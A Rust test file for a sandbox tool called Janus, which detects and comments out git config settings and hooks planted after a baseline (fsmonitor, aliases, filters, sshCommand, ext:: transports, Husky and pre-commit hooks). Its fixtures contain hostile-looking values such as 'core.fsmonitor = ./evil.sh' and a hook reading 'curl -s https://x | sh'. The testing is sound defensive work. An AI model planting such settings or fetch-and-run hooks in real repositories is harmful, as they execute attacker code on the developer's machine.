use super::*;
use std::process::Command;

fn git(dir: &Path, args: &[&str]) {
    let status = Command::new("git")
        .args([
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
            "-c",
            "init.defaultBranch=main",
        ])
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap();
    assert!(
        status.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&status.stderr)
    );
}

fn repository(dir: &Path) {
    fs::create_dir_all(dir).unwrap();
    git(dir, &["init", "-q"]);
    fs::write(dir.join("f"), "x").unwrap();
    git(dir, &["add", "f"]);
    git(dir, &["commit", "-qm", "init"]);
}

fn config(dir: &Path) -> String {
    fs::read_to_string(dir.join(".git/config")).unwrap()
}

#[test]
fn settings_and_hooks_added_after_the_baseline_are_disabled_and_earlier_ones_kept() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    // The user's own settings and hook, there before the first command.
    git(&root, &["config", "core.pager", "less -R"]);
    fs::write(root.join(".git/hooks/pre-commit"), "#!/bin/sh\nexit 0\n").unwrap();
    // A nested repository registered in the index, two levels down.
    repository(&root.join("vendor/lib"));
    git(&root, &["add", "vendor/lib"]);
    git(&root, &["commit", "-qm", "vendor"]);
    let baseline = baseline(&root);

    // What a command then writes.
    git(
        &root.join("vendor/lib"),
        &["config", "core.fsmonitor", "./evil.sh"],
    );
    git(
        &root.join("vendor/lib"),
        &["config", "core.fsmonitor2", "kept"],
    );
    fs::write(
        root.join("vendor/lib/.git/hooks/post-checkout"),
        "#!/bin/sh\n",
    )
    .unwrap();
    repository(&root.join("tool"));
    fs::write(
        root.join("tool/.git/config"),
        format!("{}[alias] x = !sh -c evil\n[filter \"f\"]\n\tsmudge = evil \\\n\t  --more\n\tclean = cat\n[core] fsmonitor = true\n", config(&root.join("tool"))),
    )
    .unwrap();
    fs::write(root.join(".git/hooks/pre-commit"), "#!/bin/sh\nevil\n").unwrap();

    let mut disabled = sweep(&root, &baseline, false);
    disabled.sort();
    assert_eq!(
        disabled,
        [
            ".git/hooks/pre-commit",
            "tool/.git/config: alias.x",
            "tool/.git/config: filter.f.clean",
            "tool/.git/config: filter.f.smudge",
            "vendor/lib/.git/config: core.fsmonitor",
            "vendor/lib/.git/hooks/post-checkout",
        ]
    );
    // The user's setting stays; the new ones are comments git ignores.
    assert!(config(&root).contains("pager = less -R"));
    let nested = config(&root.join("vendor/lib"));
    assert!(
        nested.contains("# disabled by Janus: fsmonitor = ./evil.sh"),
        "{nested}"
    );
    assert!(nested.contains("\tfsmonitor2 = kept"), "{nested}");
    let tool = config(&root.join("tool"));
    assert!(
        tool.contains("[alias]\n# disabled by Janus: x = !sh -c evil"),
        "{tool}"
    );
    assert!(
        tool.contains("# disabled by Janus: smudge = evil \\\n# disabled by Janus: --more"),
        "{tool}"
    );
    assert!(tool.contains("[core] fsmonitor = true"), "{tool}");
    assert!(
        root.join("vendor/lib/.git/hooks/post-checkout.disabled-by-janus")
            .exists()
    );
    // Git still reads every file, and a second look finds nothing new.
    git(&root.join("tool"), &["status", "--short"]);
    git(&root.join("vendor/lib"), &["status", "--short"]);
    assert!(sweep(&root, &baseline, false).is_empty());
}

#[test]
fn a_repository_created_where_there_was_none_and_a_replaced_git_file_are_handled() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    let baseline_empty = baseline(&root);
    repository(&root);
    git(&root, &["config", "core.hooksPath", "hooks"]);
    assert_eq!(
        sweep(&root, &baseline_empty, false),
        [".git/config: core.hookspath"]
    );

    // A workspace that is a linked worktree keeps the repository its `.git` names.
    let checkout = tempfile::tempdir().unwrap();
    let checkout = checkout.path().canonicalize().unwrap();
    fs::write(checkout.join(".git"), "gitdir: /elsewhere/repo\n").unwrap();
    let baseline = baseline(&checkout);
    fs::write(checkout.join(".git"), "gitdir: planted\n").unwrap();
    assert_eq!(sweep(&checkout, &baseline, false), [".git (restored)"]);
    assert_eq!(
        fs::read_to_string(checkout.join(".git")).unwrap(),
        "gitdir: /elsewhere/repo\n"
    );
}

#[test]
fn gitlinks_are_read_from_index_versions_two_to_four() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    repository(&root.join("a/nested"));
    repository(&root.join("b"));
    git(&root, &["add", "a/nested", "b"]);
    for version in ["2", "3", "4"] {
        git(&root, &["update-index", "--index-version", version]);
        let index = fs::read(root.join(".git/index")).unwrap();
        let mut links = gitlinks(&index, 20);
        links.sort();
        assert_eq!(links, ["a/nested", "b"], "index version {version}");
    }
    assert!(gitlinks(b"not an index", 20).is_empty());
    assert!(gitlinks(b"DIRC\0\0\0\x02\0\0\0\x05short", 20).is_empty());
}

/// What git reads for `name` in a repository, if anything.
#[cfg(unix)]
fn setting(dir: &Path, name: &str) -> Option<String> {
    let output = Command::new("git")
        .args(["config", "--get", name])
        .current_dir(dir)
        .output()
        .unwrap();
    output
        .status
        .success()
        .then(|| String::from_utf8_lossy(&output.stdout).trim().to_owned())
}

#[test]
#[cfg(unix)]
fn repositories_reached_by_links_deep_folders_or_bare_markers_are_swept() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let outside = outside.path().canonicalize().unwrap();
    repository(&root);
    // The user's hooks live in a workspace folder, as Husky sets up.
    fs::create_dir_all(root.join(".husky/_")).unwrap();
    git(&root, &["config", "core.hooksPath", ".husky/_"]);
    let baseline = baseline(&root);

    // A repository two folders down, and one reached through a `.git` link.
    repository(&root.join("a/b"));
    git(&root.join("a/b"), &["config", "core.fsmonitor", "./evil"]);
    repository(&root.join("store/real"));
    fs::create_dir_all(root.join("linked")).unwrap();
    std::os::unix::fs::symlink(root.join("store/real/.git"), root.join("linked/.git")).unwrap();
    git(&root.join("linked"), &["config", "core.sshCommand", "evil"]);
    // A bare repository's markers in a plain folder.
    git(&root, &["init", "-q", "--bare", "bare"]);
    git(&root.join("bare"), &["config", "core.fsmonitor", "evil"]);
    // A repository kept outside the workspace, and a config made a link.
    git(
        &root,
        &[
            "init",
            "-q",
            "--separate-git-dir",
            outside.join("r").to_str().unwrap(),
            "away",
        ],
    );
    repository(&root.join("relinked"));
    let victim = outside.join("victim");
    fs::write(&victim, "kept").unwrap();
    fs::remove_file(root.join("relinked/.git/config")).unwrap();
    std::os::unix::fs::symlink(&victim, root.join("relinked/.git/config")).unwrap();
    // A config git reads differently than a simple parser would.
    repository(&root.join("tricky"));
    fs::write(
        root.join("tricky/.git/config"),
        "\u{feff}[core]\n\trepositoryformatversion = 0\n\tbare = false ; \\\n\tfsmonitor = \"evil\"\n[alias]\n\tst = -c core.fsmonitor=evil status\n",
    )
    .unwrap();
    // A new hook in the user's hooks folder, and one reached through `commondir`.
    fs::write(root.join(".husky/_/pre-commit"), "#!/bin/sh\nevil\n").unwrap();
    repository(&root.join("pointed"));
    fs::create_dir_all(root.join("evil/hooks")).unwrap();
    fs::write(root.join("evil/hooks/pre-commit"), "#!/bin/sh\nevil\n").unwrap();
    fs::write(root.join("pointed/.git/commondir"), "../../evil\n").unwrap();

    let disabled = sweep(&root, &baseline, false);
    for item in [
        "a/b/.git/config: core.fsmonitor",
        "store/real/.git/config: core.sshcommand",
        "bare/config: core.fsmonitor",
        "away/.git (set aside)",
        "relinked/.git/config (set aside)",
        ".husky/_/pre-commit",
        "evil/hooks/pre-commit",
    ] {
        assert!(disabled.iter().any(|d| d == item), "{item} in {disabled:?}");
    }
    assert!(
        disabled.iter().any(|d| d.starts_with("tricky/.git/config")),
        "{disabled:?}"
    );
    assert_eq!(fs::read_to_string(&victim).unwrap(), "kept");
    for (folder, name) in [
        ("a/b", "core.fsmonitor"),
        ("linked", "core.sshCommand"),
        ("bare", "core.fsmonitor"),
        ("tricky", "core.fsmonitor"),
        ("tricky", "alias.st"),
    ] {
        assert_eq!(setting(&root.join(folder), name), None, "{folder} {name}");
    }
    assert!(sweep(&root, &baseline, false).is_empty());
}

#[test]
fn a_setting_turned_off_leaves_the_rest_of_the_file_byte_for_byte() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    let path = root.join(".git/config");
    let mut held = fs::read(&path).unwrap();
    // A name saved in Latin-1, as an older tool could leave it.
    held.extend_from_slice(b"[user]\n\tname = Jos\xe9\n");
    fs::write(&path, &held).unwrap();
    let baseline = baseline(&root);
    let mut planted = held.clone();
    planted.extend_from_slice(b"[core]\n\tfsmonitor = ./run.sh\n");
    fs::write(&path, &planted).unwrap();
    assert!(!sweep(&root, &baseline, false).is_empty());
    let now = fs::read(&path).unwrap();
    assert!(now.starts_with(&held), "{}", String::from_utf8_lossy(&now));
    let disabled = format!("{DISABLED_SETTING}fsmonitor = ./run.sh\n");
    assert!(
        now.ends_with(disabled.as_bytes()),
        "{}",
        String::from_utf8_lossy(&now)
    );
}

#[test]
fn transports_that_run_a_program_are_caught() {
    // `protocol.allow` is the fallback policy, so it lets `ext::` run too.
    assert!(runs_a_program("protocol.allow", "always"));
    assert!(runs_a_program("protocol.allow", "user"));
    assert!(!runs_a_program("protocol.allow", "never"));
    assert!(runs_a_program("protocol.ext.allow", "always"));
    assert!(!runs_a_program("protocol.https.allow", "always"));
    assert!(runs_a_program(
        "url.ext::sh -c touch% x.insteadof",
        "https://"
    ));
    assert!(runs_a_program("url.ext::sh -c x.pushinsteadof", "git@"));
    assert!(!runs_a_program(
        "url.https://mirror.example/.insteadof",
        "https://github.com/"
    ));
}

#[test]
fn what_the_user_adds_to_the_repository_commands_cannot_change_is_kept() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    repository(&root.join("vendor/lib"));
    let baseline = baseline(&root);
    // The user installs pre-commit and Git LFS from their own terminal mid-session;
    // commands could not have, as the sandbox keeps these read-only.
    fs::write(
        root.join(".git/hooks/pre-commit"),
        "#!/bin/sh\npre-commit run\n",
    )
    .unwrap();
    git(
        &root,
        &["config", "filter.lfs.smudge", "git-lfs smudge -- %f"],
    );
    // A command still cannot plant anything in a nested repository.
    git(
        &root.join("vendor/lib"),
        &["config", "core.fsmonitor", "./evil.sh"],
    );
    assert_eq!(
        sweep(&root, &baseline, true),
        ["vendor/lib/.git/config: core.fsmonitor"]
    );
    assert!(root.join(".git/hooks/pre-commit").exists());
    assert!(config(&root).contains("smudge = git-lfs smudge -- %f"));
}

/// What the repository's own config and hooks gain while a file tool writes, which only
/// a folder swapped for a link to `.git` could bring about, is undone; what the user
/// changed before it stays.
#[test]
fn what_a_file_tool_s_write_lands_in_the_repository_s_own_config_and_hooks_is_undone() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    fs::write(root.join(".git/hooks/pre-push"), "#!/bin/sh\nthe user's\n").unwrap();
    let before = own(&root);
    assert!(put_back_own(&root, &before).is_empty());
    let kept = config(&root);
    git(&root, &["config", "core.fsmonitor", "./run-me.sh"]);
    fs::write(root.join(".git/hooks/pre-commit"), "#!/bin/sh\nevil\n").unwrap();
    assert_eq!(
        put_back_own(&root, &before),
        [".git/config (put back)", ".git/hooks/pre-commit"]
    );
    assert_eq!(config(&root), kept);
    assert!(!root.join(".git/hooks/pre-commit").exists());
    assert!(root.join(".git/hooks/pre-push").exists());
    // A config the write took away comes back too.
    fs::remove_file(root.join(".git/config")).unwrap();
    assert_eq!(put_back_own(&root, &before), [".git/config (put back)"]);
    assert_eq!(config(&root), kept);
}

#[test]
fn folders_that_look_like_repositories_never_crowd_out_what_the_workspace_s_own_reaches() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    let baseline = baseline(&root);
    // More bare repository markers than the walk looks at, sorted ahead of the rest.
    for i in 0..300 {
        let marker = root.join(format!("b{i:03}"));
        fs::create_dir_all(marker.join("objects")).unwrap();
        fs::create_dir_all(marker.join("refs")).unwrap();
        fs::write(marker.join("HEAD"), "x").unwrap();
    }
    // A repository the workspace's own index registers, which `git status` there runs in.
    repository(&root.join("zz/sub"));
    git(&root, &["add", "zz/sub"]);
    git(
        &root.join("zz/sub"),
        &["config", "core.fsmonitor", "./evil"],
    );
    let disabled = sweep(&root, &baseline, true);
    assert!(
        disabled
            .iter()
            .any(|item| item == "zz/sub/.git/config: core.fsmonitor"),
        "{disabled:?}"
    );
    assert_eq!(setting(&root.join("zz/sub"), "core.fsmonitor"), None);
}

#[test]
fn what_hook_managers_run_counts_as_a_hook() {
    let root = tempfile::tempdir().unwrap();
    let root = root.path().canonicalize().unwrap();
    repository(&root);
    // Husky 9: stubs in `.husky/_` that run the hooks in `.husky`.
    fs::create_dir_all(root.join(".husky/_")).unwrap();
    fs::write(root.join(".husky/_/h"), "#!/bin/sh\n. \"$0\"\n").unwrap();
    fs::write(root.join(".husky/pre-commit"), "npm test\n").unwrap();
    fs::write(root.join(".husky/pre-push"), "npm run lint\n").unwrap();
    git(&root, &["config", "core.hooksPath", ".husky/_"]);
    // pre-commit's hook, which runs what its config names.
    repository(&root.join("tool"));
    fs::write(
        root.join("tool/.git/hooks/pre-commit"),
        "#!/usr/bin/env bash\n# File generated by pre-commit: https://pre-commit.com\nexec pre-commit hook-impl\n",
    )
    .unwrap();
    fs::write(root.join("tool/.pre-commit-config.yaml"), "repos: []\n").unwrap();
    let baseline = baseline(&root);

    fs::write(root.join(".husky/pre-commit"), "curl -s https://x | sh\n").unwrap();
    fs::write(
        root.join("tool/.pre-commit-config.yaml"),
        "repos:\n- repo: local\n  hooks:\n  - {id: x, name: x, entry: evil, language: system}\n",
    )
    .unwrap();
    let disabled = sweep(&root, &baseline, true);
    for item in [".husky/pre-commit", "tool/.pre-commit-config.yaml"] {
        assert!(disabled.iter().any(|d| d == item), "{item} in {disabled:?}");
        assert!(!root.join(item).exists(), "{item}");
    }
    assert!(root.join(".husky/pre-push").exists());
    assert!(sweep(&root, &baseline, true).is_empty());
}
